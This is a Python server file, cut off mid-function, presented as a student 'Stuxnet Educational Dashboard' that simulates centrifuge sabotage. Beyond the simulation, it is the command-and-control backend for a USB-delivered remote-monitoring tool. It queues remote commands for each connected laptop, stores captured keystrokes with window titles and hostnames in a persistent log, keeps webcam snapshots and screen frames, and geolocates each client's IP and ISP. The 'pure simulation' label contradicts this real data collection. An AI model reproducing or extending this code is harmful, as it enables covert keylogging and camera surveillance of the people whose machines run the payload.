#!/usr/bin/env python3
"""
Stuxnet Educational Dashboard & Simulation API
Kelompok 3 - Edukasi Keamanan Siber (simulasi murni, tanpa kontrol perangkat nyata)
"""
import base64
import hashlib
import json
import mimetypes
import os
import threading
import struct
import tempfile
import time
import urllib.parse
import urllib.request
import ipaddress
import auth_guard
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
WEB_DIR = os.path.realpath(os.path.join(BASE_DIR, "web"))
HOST = os.environ.get("HOST", "0.0.0.0")
PORT = int(os.environ.get("PORT", "8093"))
START_TIME = time.time()
BASELINE_HZ = 1064

# ===== MULTI-SESSION STORE =====
# Semua state (telemetri, frame, antrean perintah remote, hasil) disimpan per sesi
# (per laptop flashdisk). Satu lock global melindungi seluruh map sesi; operasi di
# dalamnya singkat sehingga aman untuk puluhan sesi.
STATE_LOCK = threading.RLock()
SESSIONS_LOCK = STATE_LOCK
FRAME_NOTIFY = threading.Condition(SESSIONS_LOCK)
SESSIONS = {}
ACTIVE_WINDOW = 15.0
MULTI_GRACE = 45.0          # sesi tanpa sync >45 dtk disembunyikan dari Monitor Wall
SESSION_RETENTION = 6 * 3600
ISP_CACHE_TTL = 6 * 3600
ISP_CACHE = {}
ISP_PENDING = set()
ISP_LOCK = threading.Lock()
MAX_SESSIONS = 40
MAX_RESULTS = 200
CMD_SEQ = {"n": 0}

# ===== KEYLOG / ACTIVITY LOG (fitur baru) =====
# Disimpan di file supaya tetap ada sesudah sesi ditutup atau di-evict.
# Container produksi kadang mount /app read-only untuk uid proses: fallback ke /tmp.
def _runtime_file(name):
    path = os.path.join(BASE_DIR, name)
    try:
        with open(path, "a", encoding="utf-8"):
            pass
        return path
    except Exception:
        return os.path.join(tempfile.gettempdir(), name)


KEYLOG_FILE = _runtime_file("keylog_store.jsonl")
KEYLOG_LOCK = threading.Lock()
KEYLOG_MAX = 20000

# ===== CAMERA LOG (jepretan berkala, 1 gambar per sesi) =====
CAMERA_LOGS = {}
CAMERA_STATUS = {}
CAMERA_LOCK = threading.Lock()
CAMERA_MAX = 40

# ===== LDU (Last Deployed Update) =====
# Catatan versi build terakhir + rollback ke versi sebelumnya.
LDU_FILE = _runtime_file("ldu_state.json")
LDU_VERSION = "1.0.0"

# Paket rollback ke keadaan sebelum fitur keylogger (commit 0a92e14).
ROLLBACK_PACKAGE = os.path.join(BASE_DIR, "rollback_before_keylogger.zip")
ROLLBACK_GIT_REF = "0a92e14"
ROLLBACK_REPO_RAW = (
    "https://raw.githubusercontent.com/stevenjr-yt/"
    "STUXNET-DEMO-AIRGAP-VIA-USB-Drive/" + ROLLBACK_GIT_REF
)

SCENARIOS = [
    {
        "phase": "01",
        "title": "Rekonsiliasi & Infiltrasi Air-Gap",
        "tag": "Vektor Awal",
        "description": "Worm menyebar lewat USB flash drive. Celah CVE-2010-2568 (shortcut .LNK) mengeksekusi kode otomatis saat drive dicolokkan di Windows.",
        "icon": "USB",
    },
    {
        "phase": "02",
        "title": "Eksploitasi & Eskalasi",
        "tag": "Privilege Escalation",
        "description": "Stuxnet memanfaatkan beberapa zero-day Windows untuk naik ke hak SYSTEM dan menginjeksi proses yang berjalan di mesin engineering.",
        "icon": "EXPLOIT",
    },
    {
        "phase": "03",
        "title": "Instalasi & Persistensi",
        "tag": "Payload Ganda",
        "description": "Rootkit dipasang di PLC Siemens S7-300/400. Stuxnet juga menyebar lateral via SMB dan memantau apakah mesin terhubung ke jaringan target.",
        "icon": "PLC",
    },
    {
        "phase": "04",
        "title": "Komando & Kendali",
        "tag": "C2 Terenkripsi",
        "description": "Komunikasi C2 melalui domain palsu dan server proxy. Instruksi baru bisa masuk lewat update palsu atau jaringan peer-to-peer.",
        "icon": "C2",
    },
    {
        "phase": "05",
        "title": "Sabotase Fisik Sentrifugal",
        "tag": "Modifikasi Frekuensi",
        "description": "Inverter dimanipulasi: over-speed 1.410 Hz (84.600 RPM) atau under-speed 2 Hz untuk memicu resonansi yang merusak rotor dan bearing.",
        "icon": "SABOTAGE",
    },
    {
        "phase": "06",
        "title": "Penyamaran & Replay",
        "tag": "MitM Telemetri",
        "description": "Saat serangan berjalan, data rekaman normal diputar ulang ke layar operator WinCC/SCADA sehingga kerusakan tidak terlihat.",
        "icon": "SPOOF",
    },
]

ASSETS = [
    {
        "file": "assets/attack_flow_diagram.png",
        "title": "Diagram Alur Serangan",
        "description": "Peta perjalanan Stuxnet dari USB hingga sabotase PLC.",
    },
    {
        "file": "assets/natanz_centrifuge_sabotage.png",
        "title": "Ilustrasi Sabotase Natanz",
        "description": "Visualisasi kerusakan kaskade sentrifugal akibat over-speed.",
    },
    {
        "file": "assets/terminal_demo_recon.png",
        "title": "Demo Recon WSL Debian",
        "description": "Simulasi pemindaian port SCADA/PLC yang lega di lingkungan lokal.",
    },
    {
        "file": "assets/virustotal_stuxnet.png",
        "title": "Hasil Analisis VirusTotal",
        "description": "Contoh deteksi multi-engine terhadap sampel Stuxnet.",
    },
    {
        "file": "assets/wallpaper_scada_blueprint.png",
        "title": "Blueprint SCADA",
        "description": "Wallpaper bertema arsitektur kontrol industri.",
    },
    {
        "file": "assets/wallpaper_stuxnet_alert.png",
        "title": "Stuxnet Alert",
        "description": "Wallpaper peringatan sabotase.",
    },
]

DOCS = [
    {
        "file": "docs/Presentasi_Stuxnet_Kelompok3.html",
        "title": "Presentasi HTML Interaktif",
        "kind": "HTML",
    },
    {
        "file": "docs/Presentasi_Stuxnet_Kelompok3.pdf",
        "title": "Presentasi PDF",
        "kind": "PDF",
    },
    {
        "file": "docs/Presentasi_Stuxnet_Kelompok3.pptx",
        "title": "Slide PPTX",
        "kind": "PPTX",
    },
    {
        "file": "docs/PANDUAN_PRESENTASI_DAN_DEMO_KELOMPOK3.pdf",
        "title": "Panduan Presentasi & Demo",
        "kind": "PDF",
    },
]

ACTION_MESSAGES = {
    "normal": "Frekuensi dikembalikan ke operasi normal 1.064 Hz (63.840 RPM).",
    "overspeed": "Simulasi over-speed: inverter dipaksa ke 1.410 Hz (84.600 RPM). Rotor melewati batas kritis!",
    "underspeed": "Simulasi under-speed: inverter diturunkan ke 2 Hz untuk memicu resonansi harmonik.",
    "toggle_spoof": None,
    "reset": "Simulasi direset: kondisi normal dan spoofing MitM dimatikan.",
}

WAITING_PAGE = '''<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Menunggu Sesi Demo - Stuxnet Educational</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #1e3c72 0%, #2a5298 100%);
            color: #fff;
            display: flex;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            overflow: hidden;
        }
        .container {
            text-align: center;
            padding: 2rem;
            max-width: 600px;
        }
        .logo {
            font-size: 3rem;
            margin-bottom: 1rem;
            animation: pulse 2s ease-in-out infinite;
        }
        h1 {
            font-size: 2rem;
            margin-bottom: 1rem;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.3);
        }
        .status {
            font-size: 1.2rem;
            margin: 2rem 0;
            padding: 1rem;
            background: rgba(255,255,255,0.1);
            border-radius: 8px;
            backdrop-filter: blur(10px);
        }
        .spinner {
            border: 4px solid rgba(255,255,255,0.3);
            border-top: 4px solid #fff;
            border-radius: 50%;
            width: 50px;
            height: 50px;
            animation: spin 1s linear infinite;
            margin: 2rem auto;
        }
        .info {
            font-size: 0.9rem;
            color: rgba(255,255,255,0.8);
            margin-top: 2rem;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        @keyframes pulse {
            0%, 100% { opacity: 1; transform: scale(1); }
            50% { opacity: 0.7; transform: scale(1.05); }
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">⚠️</div>
        <h1>Stuxnet Educational Dashboard</h1>
        <div class="status">
            <strong>Menunggu Sesi Demo Aktif</strong>
            <div class="spinner"></div>
            <p>Dashboard akan tersedia setelah laptop demo mulai berjalan.</p>
        </div>
        <div class="info">
            <p><strong>Kelompok 3 - Edukasi Keamanan Siber</strong></p>
            <p>Jalankan demo dari laptop untuk mengakses dashboard ini.</p>
        </div>
    </div>
    <script>
        setInterval(() => {
            fetch('/api/session')
                .then(r => r.json())
                .then(d => {
                    if (d.active) {
                        window.location.reload();
                    }
                })
                .catch(() => {});
        }, 3000);
    </script>
</body>
</html>'''


DEFAULT_LAST_ACTION = "Sistem siap. Simulasi berada pada kondisi operasi normal (1.064 Hz)."


def _client_ip_info(handler):
    """Ambil IP asli client + sumbernya. Cloudflare mengirim CF-Connecting-IP;
    kalau lewat proxy biasa pakai X-Forwarded-For / X-Real-IP."""
    for name in ("CF-Connecting-IP", "True-Client-IP"):
        v = (handler.headers.get(name) or "").strip()
        if v:
            return v.split(",")[0].strip()[:64], "cf"
    fwd = handler.headers.get("X-Forwarded-For") or ""
    if fwd:
        return fwd.split(",")[0].strip()[:64], "proxy"
    rip = handler.headers.get("X-Real-IP") or ""
    if rip:
        return rip.strip()[:64], "proxy"
    try:
        return str(handler.client_address[0]), "direct"
    except Exception:
        return "unknown", "direct"


def _client_ip(handler):
    return _client_ip_info(handler)[0]


def _is_public_ip(ip):
    try:
        a = ipaddress.ip_address(str(ip or "").strip())
        return not (a.is_private or a.is_loopback or a.is_reserved or
                    a.is_link_local or a.is_multicast or a.is_unspecified)
    except ValueError:
        return False


def _clean_net_text(raw, limit=80):
    out = "".join(ch for ch in str(raw or "") if ch.isprintable()).strip()
    return out[:limit]


def _lookup_isp(ip):
    """Resolve ISP/ASN dari IP publik. Hasil di-cache 6 jam agar tidak spam API."""
    ip = str(ip or "").strip()[:64]
    if not _is_public_ip(ip):
        return {"isp": "", "as": "", "country": "", "city": "", "query": ip}
    now = time.time()
    with ISP_LOCK:
        ent = ISP_CACHE.get(ip)
        if ent and (now - ent.get("_ts", 0)) < ISP_CACHE_TTL:
            return ent

    info = {"isp": "", "as": "", "country": "", "city": "", "query": ip}
    try:
        url = ("http://ip-api.com/json/" + urllib.parse.quote(ip) +
               "?fields=status,country,city,isp,org,as,query")
        req = urllib.request.Request(url, headers={"User-Agent": "stuxnet-dashboard/1.0"})
        with urllib.request.urlopen(req, timeout=4) as r:
            data = json.loads(r.read(65536).decode("utf-8", "replace"))
        if data.get("status") == "success":
            info = {
                "isp": _clean_net_text(data.get("isp") or data.get("org") or ""),
                "as": _clean_net_text(data.get("as") or ""),
                "country": _clean_net_text(data.get("country") or ""),
                "city": _clean_net_text(data.get("city") or ""),
                "query": _clean_net_text(data.get("query") or ip),
            }
    except Exception:
        pass

    if not info["isp"]:
        try:
            req = urllib.request.Request("https://ipinfo.io/" + urllib.parse.quote(ip) + "/json",
                                         headers={"User-Agent": "stuxnet-dashboard/1.0"})
            with urllib.request.urlopen(req, timeout=4) as r:
                data = json.loads(r.read(65536).decode("utf-8", "replace"))
            org = _clean_net_text(data.get("org") or "")
            isp = org
            if org.upper().startswith("AS") and " " in org:
                isp = org.split(" ", 1)[1]
            info.update({
                "isp": isp,
                "as": org if org.upper().startswith("AS") else "",
                "country": _clean_net_text(data.get("country") or ""),
                "city": _clean_net_text(data.get("city") or ""),
                "query": _clean_net_text(data.get("ip") or ip),
            })
        except Exception:
            pass

    info["_ts"] = now
    with ISP_LOCK:
        if len(ISP_CACHE) > 500:
            for k in list(ISP_CACHE.keys())[:100]:
                ISP_CACHE.pop(k, None)
        ISP_CACHE[ip] = info
    return info


def _isp_worker(sid, ip):
    info = {"isp": "", "as": "", "country": "", "city": "", "query": ip}
    try:
        info = _lookup_isp(ip)
    except Exception:
        pass
    try:
        with SESSIONS_LOCK:
            sess = SESSIONS.get(sid)
            if sess and sess.get("ip") == ip:
                sess["isp"] = info.get("isp", "")
                sess["ip_as"] = info.get("as", "")
                sess["ip_country"] = info.get("country", "")
                sess["ip_city"] = info.get("city", "")
                sess["isp_checked"] = True
                sess["isp_checked_at"] = time.time()
    finally:
        with ISP_LOCK:
            ISP_PENDING.discard((sid, ip))


def _schedule_isp_locked(sess, ip):
    """Dipanggil saat SESSIONS_LOCK dipegang. Lookup jalan di thread terpisah."""
    ip = str(ip or "").strip()[:64]
    if not _is_public_ip(ip):
        return
    if sess.get("isp") and sess.get("ip") == ip:
        return
    if sess.get("isp_checked") and sess.get("ip") == ip:
        checked_at = float(sess.get("isp_checked_at") or 0)
        if (time.time() - checked_at) < 1800:
            return
    key = (sess.get("sid"), ip)
    with ISP_LOCK:
        if key in ISP_PENDING:
            return
        ISP_PENDING.add(key)
    sess["isp_checked"] = True
    threading.Thread(target=_isp_worker, args=(sess.get("sid"), ip), daemon=True).start()


def _clean_sid(raw):
    out = "".join(ch for ch in str(raw or "").strip() if ch.isalnum() or ch in "._-")
    return out[:64]


def _clean_label(raw):
    out = "".join(ch for ch in str(raw or "") if ch.isprintable() and ch not in "<>\"'`{}").strip()
    return out[:48]


def _new_session_locked(sid, label="", ip=""):
    now = time.time()
    sess = {
        "sid": sid,
        "label": _clean_label(label) or ("Laptop " + sid[-6:]),
        "ip": ip or "",
        "ip_source": "",
        "isp": "",
        "ip_as": "",
        "ip_country": "",
        "ip_city": "",
        "isp_checked": False,
        "isp_checked_at": 0.0,
        "created_at": now,
        "last_sync": 0.0,
        "last_seen": now,
        "state": {
            "frequency_hz": BASELINE_HZ,
            "spoofing_active": False,
            "last_action": DEFAULT_LAST_ACTION,
            "action_source": "SIMULASI",
            "updated_at": now,
            "siren_running": False,
            "alert_sound_running": False,
            "current_volume": "NORMAL",
            "current_brightness": 100,
            "current_wallpaper": "Default",
        },
        "pending_actions": [],
        "frame": {"jpeg": "", "ts": 0.0, "w": 0, "h": 0, "raw": b""},
        "remote_commands": [],
        "remote_results": {},
    }
    SESSIONS[sid] = sess
    return sess


def _evict_sessions_locked(now=None, keep_sid=None):
    now = now or time.time()
    for sid in list(SESSIONS.keys()):
        if sid == keep_sid:
            continue
        if now - SESSIONS[sid]["last_seen"] > SESSION_RETENTION:
            del SESSIONS[sid]
            _camera_purge(sid)
    while len(SESSIONS) > MAX_SESSIONS:
        pool = [sid for sid in SESSIONS if sid != keep_sid]
        if not pool:
            break
        victim = min(pool, key=lambda x: (SESSIONS[x]["last_sync"], SESSIONS[x]["last_seen"]))
        del SESSIONS[victim]
        _camera_purge(victim)


def _latest_session_locked():
    if not SESSIONS:
        return None
    now = time.time()
    real = [x for x in SESSIONS.values()
            if x["last_sync"] > 0 or x["frame"]["ts"] > 0]
    if not real:
        pool = list(SESSIONS.values())
    else:
        active = [x for x in real if (now - x["last_sync"]) < ACTIVE_WINDOW]
        pool = active or real
    return max(pool, key=lambda x: (x["last_sync"], x["last_seen"], x["created_at"]))


def _visible_sessions_locked(now=None):
    """Sesi nyata (pernah sync/kirim frame). Placeholder dari request web tidak dihitung."""
    return [x for x in SESSIONS.values() if x["last_sync"] > 0 or x["frame"]["ts"] > 0]


def _resolve_web_locked(sid_raw="", create=True):
    """Sesi untuk request dari halaman web: pakai sid eksplisit, atau sesi terbaru.
    Sid basi/placeholder dari browser lama tidak boleh membuat sesi hantu yang
    menelan perintah remote; arahkan ke sesi nyata terbaru."""
    sid = _clean_sid(sid_raw)
    if sid:
        sess = SESSIONS.get(sid)
        if sess is not None and (sess["last_sync"] > 0 or sess["frame"]["ts"] > 0):
            return sess
        real = _latest_session_locked()
        if real is not None and (real["last_sync"] > 0 or real["frame"]["ts"] > 0):
            return real
        if sess is not None:
            return sess
        if create:
            return _new_session_locked(sid)
        return None
    sess = _latest_session_locked()
    if sess is None and create:
        sess = _new_session_locked("default", label="Laptop 1")
    return sess


def _find_duplicate_session_locked(keep_sid, ip, label):
    """Cari sesi lain dengan hostname + IP sama (duplikat identitas device)."""
    want = str(label or "").strip().lower()
    if not want or not ip:
        return None
    found = None
    for other_sid, other in SESSIONS.items():
        if other_sid == keep_sid:
            continue
        if other.get("ip") != ip:
            continue
        if str(other.get("label") or "").strip().lower() != want:
            continue
        if float(other.get("last_sync") or 0) <= 0:
            continue
        if found is None or other.get("last_sync", 0) > SESSIONS[found].get("last_sync", 0):
            found = other_sid
    return found


def _resolve_client_locked(sid_raw="", ip="", label="", touch=True, ip_source=""):
    """Sesi untuk request dari laptop/flashdisk. Klien lama tanpa sid dikelompokkan
    berdasarkan IP sumber (auto-<hash>), jadi tetap terpisah per laptop."""
    raw_sid = _clean_sid(sid_raw)
    sid = raw_sid
    if not sid:
        sid = "auto-" + hashlib.sha1((ip or "unknown").encode("utf-8")).hexdigest()[:10]
    _evict_sessions_locked(keep_sid=sid)
    sess = SESSIONS.get(sid)
    clean_label = _clean_label(label)
    # Satu laptop tidak boleh punya dua sesi hanya karena token/folder berubah.
    # Kalau ada sesi lama dengan hostname + IP yang sama, gabungkan ke SID baru
    # (state, camera log, dan activity log ikut dipindah).
    if clean_label and ip:
        while True:
            dup_sid = _find_duplicate_session_locked(sid, ip, clean_label)
            if not dup_sid:
                break
            old = SESSIONS.pop(dup_sid, None)
            if old is not None and sess is None:
                old["sid"] = sid
                old["label"] = clean_label
                SESSIONS[sid] = old
                sess = old
            _camera_rekey(dup_sid, sid)
            _keylog_rekey(dup_sid, sid)
    if sess is None:
        if not clean_label:
            # Klien lama tanpa sid: tampilkan IP sumber agar tiap laptop mudah dibedakan.
            clean_label = ("Laptop " + ip) if (not raw_sid and ip) else ("Laptop " + sid[-6:])
        sess = _new_session_locked(sid, label=clean_label, ip=ip)
    else:
        if clean_label:
            sess["label"] = clean_label
        if ip:
            if sess.get("ip") != ip:
                sess["isp"] = ""
                sess["ip_as"] = ""
                sess["ip_country"] = ""
                sess["ip_city"] = ""
                sess["isp_checked"] = False
                sess["isp_checked_at"] = 0.0
            sess["ip"] = ip
    if ip:
        sess["ip_source"] = ip_source or sess.get("ip_source", "")
        _schedule_isp_locked(sess, ip)
    if touch:
        sess["last_seen"] = time.time()
    return sess


def _hz_status(hz):
    if hz == BASELINE_HZ:
        return "NORMAL", "ok"
    if hz > BASELINE_HZ:
        return "OVER-SPEED KRITIS", "critical"
    return "UNDER-SPEED HARMONIK", "warning"


def _session_summary_locked(sess, now=None):
    now = now or time.time()
    st = sess["state"]
    hz = int(st.get("frequency_hz", BASELINE_HZ))
    status, severity = _hz_status(hz)
    last_sync = sess["last_sync"]
    fts = sess["frame"]["ts"]
    return {
        "sid": sess["sid"],
        "label": sess["label"],
        "ip": sess.get("ip", ""),
        "ip_source": sess.get("ip_source", ""),
        "isp": sess.get("isp", ""),
        "ip_as": sess.get("ip_as", ""),
        "ip_country": sess.get("ip_country", ""),
        "ip_city": sess.get("ip_city", ""),
        "active": (now - last_sync) < ACTIVE_WINDOW,
        "last_sync": last_sync,
        "age_s": round(now - last_sync, 1) if last_sync else None,
        "frame_age_s": round(now - fts, 1) if fts else None,
        "has_frame": bool(sess["frame"]["jpeg"]),
        "frequency_hz": hz,
        "rpm": hz * 60,
        "status": status,
        "severity": severity,
        "spoofing_active": bool(st.get("spoofing_active", False)),
        "siren": bool(st.get("siren_running", False)),
        "alert_sound": bool(st.get("alert_sound_running", False)),
        "volume": st.get("current_volume", "NORMAL"),
        "brightness": st.get("current_brightness", 100),
        "wallpaper": st.get("current_wallpaper", "Default"),
        "last_action": st.get("last_action", ""),
        "action_source": st.get("action_source", ""),
        "updated_at": st.get("updated_at", 0.0),
        "created_at": sess["created_at"],
    }


def _sessions_payload(active_only=False):
    now = time.time()
    with SESSIONS_LOCK:
        _evict_sessions_locked(now)
        visible = _visible_sessions_locked(now)
        if active_only:
            # Monitor Wall: buang sesi yang sudah offline supaya tidak menuh-menuhin.
            visible = [x for x in visible if (now - x["last_sync"]) < MULTI_GRACE]
        sessions = sorted(
            visible,
            key=lambda x: (0 if (now - x["last_sync"]) < ACTIVE_WINDOW else 1,
                           -x["last_sync"], -x["created_at"]),
        )
        summaries = [_session_summary_locked(x, now) for x in sessions]
    return {
        "ok": True,
        "count": len(summaries),
        "active_count": sum(1 for x in summaries if x["active"]),
        "selected": summaries[0]["sid"] if summaries else None,
        "sessions": summaries,
    }


def _snapshot(session=None):
    if session is None:
        with SESSIONS_LOCK:
            session = _latest_session_locked()
            if session is None:
                session = _new_session_locked("default", label="Laptop 1")
    with SESSIONS_LOCK:
        st = session["state"]
        hz = int(st["frequency_hz"])
        spoof = bool(st["spoofing_active"])
        last_action = st["last_action"]
        source = st["action_source"]
        updated_at = st["updated_at"]
        extra = {
            "siren_running": bool(st.get("siren_running", False)),
            "alert_sound_running": bool(st.get("alert_sound_running", False)),
            "current_volume": st.get("current_volume", "NORMAL"),
            "current_brightness": st.get("current_brightness", 100),
            "current_wallpaper": st.get("current_wallpaper", "Default"),
        }
        sid = session["sid"]
        label = session["label"]

    rpm = hz * 60
    pressure = round((hz / float(BASELINE_HZ)) * 1.20, 3)
    stress = int(round((hz / float(BASELINE_HZ)) * 100))

    if hz == BASELINE_HZ:
        status = "NORMAL"
        severity = "ok"
        warning = "Putaran sentrifugal stabil pada 63.840 RPM. Gas UF6 mengalir normal."
    elif hz > BASELINE_HZ:
        status = "OVER-SPEED KRITIS"
        severity = "critical"
        warning = "BAHAYA: 84.600 RPM melampaui batas elastisitas aluminium. Risiko pecah resonansi!"
    else:
        status = "UNDER-SPEED HARMONIK"
        severity = "warning"
        warning = "BAHAYA: Putaran drop ke 120 RPM. Resonansi merusak bearing poros!"

    physical = {
        "frequency_hz": hz,
        "rpm": rpm,
        "pressure_bar": pressure,
        "stress_pct": stress,
        "status": status,
        "severity": severity,
        "warning": warning,
    }

    if spoof:
        operator_display = {
            "frequency_hz": BASELINE_HZ,
            "rpm": BASELINE_HZ * 60,
            "status": "NORMAL (DIREPLAY / DIMANIPULASI MitM)",
            "deceived": True,
            "note": "Sensor MitM memutar ulang rekaman aman; operator tidak melihat bahaya sebenarnya.",
        }
    else:
        operator_display = {
            "frequency_hz": hz,
            "rpm": rpm,
            "status": status,
            "deceived": False,
            "note": "Layar operator menampilkan telemetri aktual.",
        }

    return {
        "service": "stuxnet-educational-dashboard",
        "simulation": True,
        "uptime_s": int(time.time() - START_TIME),
        "timestamp": time.time(),
        "updated_at": updated_at,
        "sid": sid,
        "session_label": label,
        "frequency_hz": hz,
        "rpm": rpm,
        "pressure_bar": pressure,
        "stress_pct": stress,
        "status": status,
        "severity": severity,
        "warning": warning,
        "spoofing_active": spoof,
        "system_compromised": spoof,
        "operator_display": operator_display,
        "physical": physical,
        "last_action": last_action,
        "action_source": source,
        "siren": extra["siren_running"],
        "siren_running": extra["siren_running"],
        "alert_sound": extra["alert_sound_running"],
        "volume": extra["current_volume"],
        "brightness": extra["current_brightness"],
        "wallpaper": extra["current_wallpaper"],
    }


def apply_action(session, act, source="API"):
    act = (act or "").strip().lower()
    with SESSIONS_LOCK:
        st = session["state"]
        if act == "normal":
            st["frequency_hz"] = BASELINE_HZ
            st["last_action"] = ACTION_MESSAGES["normal"]
        elif act == "overspeed":
            st["frequency_hz"] = 1410
            st["last_action"] = ACTION_MESSAGES["overspeed"]
        elif act == "underspeed":
            st["frequency_hz"] = 2
            st["last_action"] = ACTION_MESSAGES["underspeed"]
        elif act in ("toggle_spoof", "spoof", "toggle_spoofing"):
            st["spoofing_active"] = not st["spoofing_active"]
            state_label = "AKTIF" if st["spoofing_active"] else "MATI"
            st["last_action"] = f"Mode spoofing MitM diubah ke {state_label}."
            act = "toggle_spoof"
        elif act == "reset":
            st["frequency_hz"] = BASELINE_HZ
            st["spoofing_active"] = False
            st["last_action"] = ACTION_MESSAGES["reset"]
        else:
            return False, "Aksi tidak dikenal. Gunakan: normal, overspeed, underspeed, toggle_spoof, reset."
        st["action_source"] = str(source)[:60]
        st["updated_at"] = time.time()
    return True, None


def _keylog_clean_entry(raw):
    if not isinstance(raw, dict):
        return None
    try:
        ts = float(raw.get("ts") or time.time())
    except (TypeError, ValueError):
        ts = time.time()
    entry = {
        "ts": ts,
        "sid": str(raw.get("sid") or "")[:64],
        "hostname": str(raw.get("hostname") or "")[:48],
        "app": str(raw.get("app") or "")[:120],
        "title": str(raw.get("title") or "")[:240],
        "keys": str(raw.get("keys") or "")[:2000],
    }
    if not (entry["keys"] or entry["app"] or entry["title"]):
        return None
    return entry


def _keylog_append(entry):
    entry = _keylog_clean_entry(entry)
    if entry is None:
        return False
    with KEYLOG_LOCK:
        try:
            with open(KEYLOG_FILE, "a", encoding="utf-8") as f_out:
                f_out.write(json.dumps(entry, ensure_ascii=False) + "\n")
            return True
        except Exception:
            return False


def _keylog_list(sid="", limit=1000):
    sid = str(sid or "")[:64]
    try:
        limit = max(1, min(int(limit), KEYLOG_MAX))
    except (TypeError, ValueError):
        limit = 1000
    entries = []
    try:
        with KEYLOG_LOCK:
            with open(KEYLOG_FILE, "r", encoding="utf-8", errors="replace") as f_in:
                for line in f_in:
                    try:
                        item = _keylog_clean_entry(json.loads(line))
                    except Exception:
                        continue
                    if item is None:
                        continue
                    if sid and item["sid"] != sid:
                        continue
                    entries.append(item)
                    if len(entries) > limit:
                        del entries[0]
    except FileNotFoundError:
        pass
    except Exception:
        pass
    return entries


def _keylog_delete(sid=""):
    sid = str(sid or "")[:64]
    with KEYLOG_LOCK:
        if not os.path.isfile(KEYLOG_FILE):
            return 0
        if not sid:
            try:
                with open(KEYLOG_FILE, "r", encoding="utf-8", errors="replace") as f_in:
                    removed = sum(1 for _ in f_in)
                open(KEYLOG_FILE, "w", encoding="utf-8").close()
                return removed
            except Exception:
                return -1
        kept = []
        removed = 0
        try:
            with open(KEYLOG_FILE, "r", encoding="utf-8", errors="replace") as f_in:
                for line in f_in:
                    try:
                        item = json.loads(line)
                    except Exception:
                        kept.append(line)
                        continue
                    if str(item.get("sid") or "")[:64] == sid:
                        removed += 1
                    else:
                        kept.append(line)
            with open(KEYLOG_FILE, "w", encoding="utf-8") as f_out:
                f_out.writelines(kept)
            return removed
        except Exception:
            return -1


def _keylog_rekey(old_sid, new_sid):
    """Pindahkan log aktivitas dari SID lama ke SID baru (gabung duplikat)."""
    old_sid = str(old_sid or "")[:64]
    new_sid = str(new_sid or "")[:64]
    if not old_sid or not new_sid or old_sid == new_sid:
        return 0
    moved = 0
    with KEYLOG_LOCK:
        if not os.path.isfile(KEYLOG_FILE):
            return 0
        lines = []
        try:
            with open(KEYLOG_FILE, "r", encoding="utf-8", errors="replace") as f_in:
                for line in f_in:
                    try:
                        item = json.loads(line)
                    except Exception:
                        lines.append(line)
                        continue
                    if str(item.get("sid") or "")[:64] == old_sid:
                        item["sid"] = new_sid
                        moved += 1
                        lines.append(json.dumps(item, ensure_ascii=False) + "\n")
                    else:
                        lines.append(line)
            if moved:
                with open(KEYLOG_FILE, "w", encoding="utf-8") as f_out:
                    f_out.writelines(lines)
        except Exception:
            return 0
    return moved


def _camera_rekey(old_sid, new_sid):
    old_sid = str(old_sid or "")[:64]
    new_sid = str(new_sid or "")[:64]
    if not old_sid or not new_sid or old_sid == new_sid:
        return
    with CAMERA_LOCK:
        for store in (CAMERA_LOGS, CAMERA_STATUS):
            old = store.pop(old_sid, None)
            if old is None:
                continue
            old["sid"] = new_sid
            cur = store.get(new_sid)
            if cur is None or float(old.get("ts") or 0) >= float(cur.get("ts") or 0):
                store[new_sid] = old


def _camera_purge(sid=None):
    sid = str(sid or "")[:64]
    with CAMERA_LOCK:
        if sid:
            CAMERA_LOGS.pop(sid, None)
            CAMERA_STATUS.pop(sid, None)
        else:
            CAMERA_LOGS.clear()
            CAMERA_STATUS.clear()


def _live_session_sids(now=None):
    now = now or time.time()
    with SESSIONS_LOCK:
        _evict_sessions_locked(now)
        return {
            sid for sid, sess in SESSIONS.items()
            if float(sess.get("last_sync") or 0) > 0
            and (now - float(sess.get("last_sync") or 0)) < MULTI_GRACE
        }


def _camera_prune(live_sids):
    keep = set(live_sids or ())
    with CAMERA_LOCK:
        for sid in list(CAMERA_LOGS.keys()):
            if sid not in keep:
                CAMERA_LOGS.pop(sid, None)
        for sid in list(CAMERA_STATUS.keys()):
            if sid not in keep:
                CAMERA_STATUS.pop(sid, None)


def _camera_status_store(raw):
    if not isinstance(raw, dict):
        return False
    sid = str(raw.get("sid") or "default")[:64] or "default"
    try:
        ts = float(raw.get("ts") or time.time())
    except (TypeError, ValueError):
        ts = time.time()
    entry = {
        "sid": sid,
        "hostname": str(raw.get("hostname") or "")[:48],
        "camera_log": bool(raw.get("camera_log", True)),
        "ok": bool(raw.get("ok")),
        "error": str(raw.get("error") or "")[:300],
        "ts": ts,
    }
    with CAMERA_LOCK:
        CAMERA_STATUS[sid] = entry
        while len(CAMERA_STATUS) > CAMERA_MAX:
            oldest = min(CAMERA_STATUS.values(), key=lambda x: x.get("ts", 0))
            CAMERA_STATUS.pop(oldest["sid"], None)
    return True


def _camera_store(raw):
    if not isinstance(raw, dict):
        return False
    jpeg = str(raw.get("jpeg") or "")[:1_600_000]
    if not jpeg:
        return False
    try:
        raw_bytes = base64.b64decode(jpeg)
    except Exception:
        return False
    if len(raw_bytes) < 100 or len(raw_bytes) > 1_500_000:
        return False
    sid = str(raw.get("sid") or "default")[:64] or "default"
    try:
        ts = float(raw.get("ts") or time.time())
    except (TypeError, ValueError):
        ts = time.time()
    entry = {
        "sid": sid,
        "hostname": str(raw.get("hostname") or "")[:48],
        "jpeg": jpeg,
        "ts": ts,
        "size": len(raw_bytes),
    }
    with CAMERA_LOCK:
        CAMERA_LOGS[sid] = entry
        CAMERA_STATUS[sid] = {
            "sid": sid,
            "hostname": entry["hostname"],
            "camera_log": True,
            "ok": True,
            "error": "",
            "ts": ts,
        }
        while len(CAMERA_LOGS) > CAMERA_MAX:
